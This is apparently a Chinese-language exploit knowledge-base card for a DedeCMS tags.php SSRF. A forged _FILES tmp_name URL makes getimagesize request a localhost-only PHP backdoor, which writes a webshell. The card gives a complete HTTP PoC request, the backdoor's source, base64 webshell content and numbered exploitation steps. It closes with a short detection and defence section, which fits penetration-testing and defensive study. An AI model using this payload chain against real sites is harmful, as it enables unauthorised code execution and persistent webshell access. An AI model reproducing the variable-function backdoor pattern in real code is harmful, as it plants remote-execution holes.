---
id: web-generic-ssrf-dedecms-tags-php-fake-files-tmpname-getimagesize
title: DedeCMS tags.php dopost=save 伪造 _FILES[lsa][tmp_name] 为 URL：getimagesize 远程请求形成 SSRF，打仅 127.0.0.1 可访问的接口写 webshell
type: scenario
domain: web
path: web/generic/ssrf
technique: dedecms-tags-php-fake-files-tmpname-getimagesize-ssrf
tags:
- php
- cms
- dedecms
- ssrf
- getimagesize
- files-forge
- localhost
- webshell
- web
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1451
  verified_at: '2026-12-21T03:40:22+08:00'
  notes: 已对照原文核对：POST /tags.php dopost=save&_FILES[lsa][tmp_name]=http://127.0.0.1/1.php?a=assert%26b=file_put_contents($_GET[1],base64_decode($_GET[2]));%261=./uploads/soft/aaaa.php%262=PD9waHAgcGhwaW5mbygpOyA/Pg==&_FILES[lsa][name]=0&_FILES[lsa][size]=0&_FILES[lsa][type]=image/gif 与原文逐字一致（Content-Length 251、%26 编码、; 位置一致）；1.php 源码与 getimagesize 远程请求说明与原文一致；卡内注明原未贴 tags.php 源码、按 payload 形态与公开通识描述，置信度 medium 合理。无版本号无 CVE，affected_versions 留空正确；domain=web 等于 path 第一段 web/generic/ssrf；非 DoS、无『未打通』；卡内无赛事名/题目名/靶场域名/flag 原值。dedup：与 DedeCMS 后台文件写/模板包含等其他卡不同链，并列保留（recommendation=new）。
url: /docs/web/generic/ssrf/web-generic-ssrf-dedecms-tags-php-fake-files-tmpname-getimagesize/
draft: false
kb_aliases:
- DedeCMS SSRF
- tags.php dopost=save SSRF
- _FILES tmp_name 伪造 URL
- getimagesize SSRF
- DedeCMS getimagesize 远程请求
- 伪造 _FILES 数组 SSRF
---

## 一句话结论

DedeCMS 的 `tags.php?dopost=save` 分支在处理 `$_FILES[lsa]` 时会拿 `tmp_name` 去调 `getimagesize()`；而普通 urlencoded POST 里 PHP 允许直接把 `_FILES[lsa][tmp_name]` 解析成任意字符串——填成 `http://127.0.0.1/...` 后，`getimagesize` 支持 http 包装器会由服务器发起远程 HTTP 请求，形成 SSRF。原文用一个仅 `127.0.0.1` 可访问的 `$_GET['a']($_GET['b'])` 接口做目标：`a=assert&b=file_put_contents($_GET[1],base64_decode($_GET[2]))` 写出 webshell。

## 原理

- **`$_FILES` 可伪造**：正常上传时 `$_FILES[...][tmp_name]` 是 PHP 生成的临时文件路径；但如果请求是普通 `application/x-www-form-urlencoded` POST，PHP 不会填充 `$_FILES`，而是把 body 里 `_FILES[lsa][tmp_name]=...` 解析成 `$_FILES['lsa']['tmp_name']` 的普通字符串。业务若不做 `is_uploaded_file()` 校验、直接把它当文件路径用，就等于接受了攻击者的任意字符串。
- **getimagesize 的远程请求**：PHP 的 `getimagesize()` 读取路径时走流包装器；`allow_url_fopen=On` 下 `http://` URL 会由服务器发起 HTTP GET（读开头若干字节判断图片头与尺寸）——原文原话「getimagesize 这个函数还可以远程 http 请求，导致可以进行 ssrf」。
- **DedeCMS tags.php**：`dopost=save` 对 `$_FILES[lsa]` 做标签/图片相关处理并调用 getimagesize 一类图片检查，未校验该路径是否是本地上传的临时文件（原文未贴 tags.php 源码，此处按 payload 形态与公开通识描述）。
- **打 127.0.0.1 接口**：原文目标机有一个 `1.php`：`if ($_SERVER['REMOTE_ADDR'] !== '127.0.0.1') die(...); $_GET['a']($_GET['b']);`。SSRF 请求从服务器本机发出，`REMOTE_ADDR=127.0.0.1` 直接通过；把代码执行塞进 query：`a=assert`、`b=file_put_contents($_GET[1],base64_decode($_GET[2]))`，再带 `1=./uploads/soft/aaaa.php`、`2=PD9waHAgcGhwaW5mbygpOyA/Pg==`（`<?php phpinfo(); ?>`）。`getimagesize` 拿到 PHP 回显（非图片）后报错无妨；`assert("file_put_contents(...)")` 已执行（PHP 7 及以前 assert 的字符串参数会当 PHP 代码求值）。
- **`&` 要编码成 `%26`**：payload 的 URL query 嵌在 `_FILES[lsa][tmp_name]` 的值里，`&` 必须写成 `%26`，否则外层 urlencoded 解析会把它当参数分隔符，tmp_name 被截断。
- **为什么成立**：用户可控的「文件路径」参数未做来源校验 + PHP 流包装器把 URL 当文件读取 = 服务器端请求；再叠加一个只认 REMOTE_ADDR 的本机接口即可升级为代码执行。

## 触发条件

- 目标为 DedeCMS，`/tags.php` 可访问（`dopost=save` 分支无需登录即可触发，原文未提认证要求）。
- `allow_url_fopen=On`（getimagesize 能走 http）。
- 内网存在仅 `127.0.0.1` 可访问的接口/后门（本例是可变函数调用 `$_GET['a']($_GET['b'])`）。
- 仅限授权测试。

## 利用步骤

1. 确认 `/tags.php` 存在；POST `dopost=save` 并把 `_FILES[lsa][tmp_name]` 设为攻击者监听 URL，观察是否收到 HTTP 请求，验证 getimagesize SSRF。
2. 把 URL 换成 `http://127.0.0.1/1.php?a=assert%26b=file_put_contents($_GET[1],base64_decode($_GET[2]))%261=./uploads/soft/aaaa.php%262=PD9waHAgcGhwaW5mbygpOyA/Pg==`。
3. 服务器 getimagesize 发起该请求 → `1.php` 中 `$_GET['a']($_GET['b'])` 即 `assert("file_put_contents($_GET[1],base64_decode($_GET[2]))")` → 在 `./uploads/soft/aaaa.php` 写入 `<?php phpinfo(); ?>`。
4. 访问 `./uploads/soft/aaaa.php` 确认 webshell 生效。

## PoC

```http
POST /tags.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 251

dopost=save&_FILES[lsa][tmp_name]=http://127.0.0.1/1.php?a=assert%26b=file_put_contents($_GET[1],base64_decode($_GET[2]));%261=./uploads/soft/aaaa.php%262=PD9waHAgcGhwaW5mbygpOyA/Pg==&_FILES[lsa][name]=0&_FILES[lsa][size]=0&_FILES[lsa][type]=image/gif
```

```php
// 目标机仅 127.0.0.1 可访问的 1.php
<?php
if ($_SERVER['REMOTE_ADDR'] !== '127.0.0.1') {
    die('Who are you? your ip is:'.$_SERVER['REMOTE_ADDR']);
}
$_GET['a']($_GET['b']);
```

`PD9waHAgcGhwaW5mbygpOyA/Pg==` → `<?php phpinfo(); ?>`。

## 变体与关联

- 关联：[[web-php-deserialization-vanilla-fetchpageinfo-ssrf-html-img-phar-getimagesize]]（getimagesize 走 URL 的同族原语，含 phar）、[[web-generic-ssrf-avatar-urlopen-internal-service]]（URL 抓取未校验内网）。
- 变体：同型原语——任何拿 `$_FILES[...][tmp_name]`/用户路径调 `getimagesize`、`file_exists`、`is_file` 等流包装器函数且不做 `is_uploaded_file` 校验的代码；SSRF 目标也可换成云元数据、内网管理接口；`a=assert&b=...` 也可换 `system`/`call_user_func` 等。
- 边界：`allow_url_fopen=Off`（http 包装器不可用）、DedeCMS 修补了 tags.php 对伪造 `$_FILES` 的处理、内网接口校验更严格（如额外 token）时该链不成立。

## 检测与防御

- 防御：对 `$_FILES` 成员必须用 `is_uploaded_file()/move_uploaded_file()` 确认是真实上传；禁止把用户字符串路径传给 getimagesize 等流包装器函数（校验 scheme/白名单）；`allow_url_fopen=Off`；内网接口不要只凭 `REMOTE_ADDR` 放行，更不要提供 `$_GET['a']($_GET['b'])` 这种可变函数调用。
- 检测：POST body 中出现 `_FILES[...][tmp_name]=http`；服务器向本机/内网发起异常 HTTP 请求；`tags.php` 的异常 `dopost=save` 请求。
